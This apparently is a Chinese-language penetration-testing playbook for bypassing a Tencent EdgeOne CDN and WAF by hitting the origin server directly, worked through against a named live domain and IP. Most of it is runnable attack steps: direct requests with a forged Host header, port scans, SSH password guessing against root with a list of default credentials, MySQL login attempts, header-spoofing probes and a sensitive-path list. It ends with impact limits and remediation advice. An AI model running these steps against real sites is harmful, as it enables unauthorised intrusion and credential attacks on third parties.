# 源站直连绕过腾讯 EdgeOne（以 qfcc99.com / 110.42.5.89 为例）

## 适用面
目标站点前置 CDN/WAF（本例腾讯 EdgeOne），但**后端源站 IP 可被公网直接命中**，且源站自身把
SSH(22)/MySQL(3306)/管理端口(888) 暴露在公网。一旦坐实，后续所有请求都打在无 WAF 的真实源站上：
WAF 规则、CC 防护、缓存、回源鉴权全部失效。

## 前置条件
- 能访问源站 IP 的公网出口，**零凭据**
- `curl`（`-k` + 必带 `Host: <主域名>`，源站按 Host 做站点授权）
- `python3` + `paramiko` + `pymysql`（TCP 层探 22/3306）
- **全程直连**：`curl --noproxy '*'` / `requests(trust_env=False)`。走 mitm 代理时该域 TLS 握手 EOF
  （curl `code=000`），会得到全阴性假结论，这是本类任务最常见的翻车点。

---

## Step 1 证书确认源站身份（最硬的一条）
```bash
openssl s_client -connect 110.42.5.89:443 -servername qfcc99.com </dev/null 2>/dev/null \
  | openssl x509 -noout -subject -issuer -ext subjectAltName
```
判据：`subject=CN=qfcc99.com`，`SAN = DNS:qfcc99.com, DNS:www.qfcc99.com`（Let's Encrypt）。
→ 该 IP 持有目标域名的合法证书，不是无关主机/共享托管。

## Step 2 动态接口逐字段比对（证明"同一后端"）
```bash
# 源站（IP + Host 头）
curl -sk --noproxy '*' https://110.42.5.89/shopApi/System/config \
  -H 'Host: qfcc99.com' -H 'Content-Type: application/json' -d '{}'
# CDN 入口（对照）
curl -sk --noproxy '*' https://qfcc99.com/shopApi/System/config \
  -H 'Content-Type: application/json' -d '{}'
```
判据：两侧同为 `200 / 2640B`，去掉 `time` 类时间字段后 JSON **完全相等**；源站响应头只有
`server: nginx` + `Set-Cookie: PHPSESSID=...`，**不含 `eo-log-uuid` / `eo-cache-status`**。
（回显内容是发卡站配置：站名、备案主体、客服、下单提示、导航——用于证明同源，敏感字段脱敏后再引用。）

## Step 3 首页 md5 兜底
```bash
curl -sk --noproxy '*' https://110.42.5.89/ -H 'Host: qfcc99.com' | md5sum
curl -sk --noproxy '*' https://qfcc99.com/ | md5sum
```
判据：两侧均 `2381B`、`md5=109ce7f05965f4e6a8313c4ab0ad3146`；仅 CDN 侧带
`eo-log-uuid: 4951057502352836271` + `eo-cache-status: MISS`。

## Step 4 端口面（naabu 必须交叉复核）
```bash
naabu -host 110.42.5.89 -port 22,80,443,888,3306,6379,8888,21,25,8080 -silent
```
```python
# 复核：naabu 对本目标误报严重，逐端口 connect_ex 才算数
import socket
for p in [22,80,443,888,3306,6379,8888,21,25,8080]:
    s=socket.socket(); s.settimeout(4)
    print(p, s.connect_ex(("110.42.5.89", p))); s.close()   # 0=开, 111=refused
```
本例真开放仅 **22 / 80 / 443 / 888 / 3306**；naabu 上报的 14238/5214/8651/18101/9500/9485/10616/
5952/10629/16018/9900/8089/9001/7007/8899/20222 经 connect_ex 全部 `111`，判误报。
（FOFA 上该 IP 的 49152-49157 dcerpc、47001/8800 HTTPAPI、7777/8000 等亦全部 refused，非本目标服务。）

## Step 5 SSH(22)：口令面验证
```python
import paramiko
t = paramiko.Transport(("110.42.5.89", 22)); t.start_client(timeout=10)
print(t.remote_version)                      # SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.18
print(t.auth_none("root"))                   # BadAuthenticationType: allowed_types=['publickey','password']
# 之后串行试 root/root、root/123456、admin/admin、root/toor、root/password、root/qfcc99、
# root/qfcc99.com、root/12345678、ubuntu/ubuntu、test/test、user/user、root/111111、root/000000
# 间隔 2~2.5s，观察是否出现锁定/限速
```
本例 13 组全部 `AuthenticationException: Authentication failed`，**无一次成功、无锁定迹象**
→ 口径是「未命中」而不是「不可打」，口令面本身是开放且无限速的。

## Step 6 MySQL(3306)：1130 判"在监听 + IP 白名单"
```python
import pymysql
pymysql.connect(host="110.42.5.89", port=3306, user="root", password="", connect_timeout=8)
# OperationalError: (1130, "Host '83.141.71.57' is not allowed to connect to this MySQL server")
```
换 root/root、root/123456 及 qfcc99/admin/mysql/test/随机用户名 → **全部同一 1130**。
判据：`1130` = 服务在监听且完成了协议握手，只是鉴权前按来源 IP 白名单拒绝（若为真拒绝连接会是
`111 connection refused`）。结论是「缺一个白名单内出口」，不是「无库服务」。

## Step 7 888 端口（本例此路不通，记负面）
`GET/POST/OPTIONS/HEAD` × `Host ∈ {IP, qfcc99.com, localhost, 127.0.0.1, pma.qfcc99.com,
phpmyadmin.qfcc99.com}` × `路径 ∈ {/, /index.html, /phpmyadmin, /phpMyAdmin, /pma, /sql.php,
/login, /db, /admin, /static/, /api}`，外加 `X-Forwarded-For / X-Real-IP / Client-IP: 127.0.0.1`
→ **全部 403 / 146B，无任何差异**，无可达面板，排除 phpMyAdmin 类猜测。

---

## 影响边界（别把暴露写成"已失陷"）
- 源站与 CDN 的 27 条敏感路径（`/.git/HEAD`、`/.env`、`/vendor/`、`/composer.json`、`/application/`、
  `/config/`、`/route/`、`/runtime/`、`/runtime/log/`、`/package/`、`/static/`、`/server-status`、
  `/phpinfo.php`、`/backup.zip`、`/.svn/`、`/.DS_Store` 等）状态码/长度/md5 **完全一致**
  → 直连本身**没有额外暴露源码或配置**，收益就是"绕过 CDN 防护"这一层。
- `/install/` → 200/300B "你已经安装过该系统…请先删除/public/目录下的 install.lock"；
  `/install.lock` → 200/0B 空文件，**不可利用**。
- 用其他同生态域名当 Host 直打源站，一律 `56B {"code":0,"msg":"系统非预期或已过期"}`
  → **单 vhost，无同源多租户旁站**（旁站枚举在源站上是白跑）。
- 本例未取得 SSH 会话、未连上数据库、未读取业务数据 → 定 **medium**；若后续拿到库/主机权限应直接升 high。

## 证伪条件（按顺序自查）
1. 证书 subject 不是目标域名 → 源站判定不成立
2. 直连 `/shopApi/System/config` 与线上不一致 → 不是同一后端
3. 源站响应头仍带 `eo-log-uuid` → 打的还是 CDN 节点（很可能是 DNS 拿到边缘 IP）
4. 3306 回 `connection refused` 而非 `1130` → 库服务未对外监听

## 常见失败原因
- **走了 mitm/平台代理**：该域 TLS 握手 EOF，curl `000`，全线假阴性 —— 必须 `--noproxy '*'`
- 直连不带 `Host: <主域名>`：源站按 Host 做站点授权，会回 `{"code":0,"msg":"系统非预期或已过期"}`
- 只信 naabu 结果：本目标误报率极高（16 个假端口），必须 connect_ex 复核
- 用 IP 做 SNI（`--resolve` 反了/直接 `https://IP` 不加 Host）：SNI 与证书不匹配时部分反代直接 400/421

## 修复建议
源站只允许 CDN 回源 IP 段访问（安全组/ACL）；关闭 888；3306/22 收敛到跳板机或内网；
核验 EdgeOne 回源鉴权头（如回源密钥/X-Forwarded-For 校验），避免回源地址被直接命中。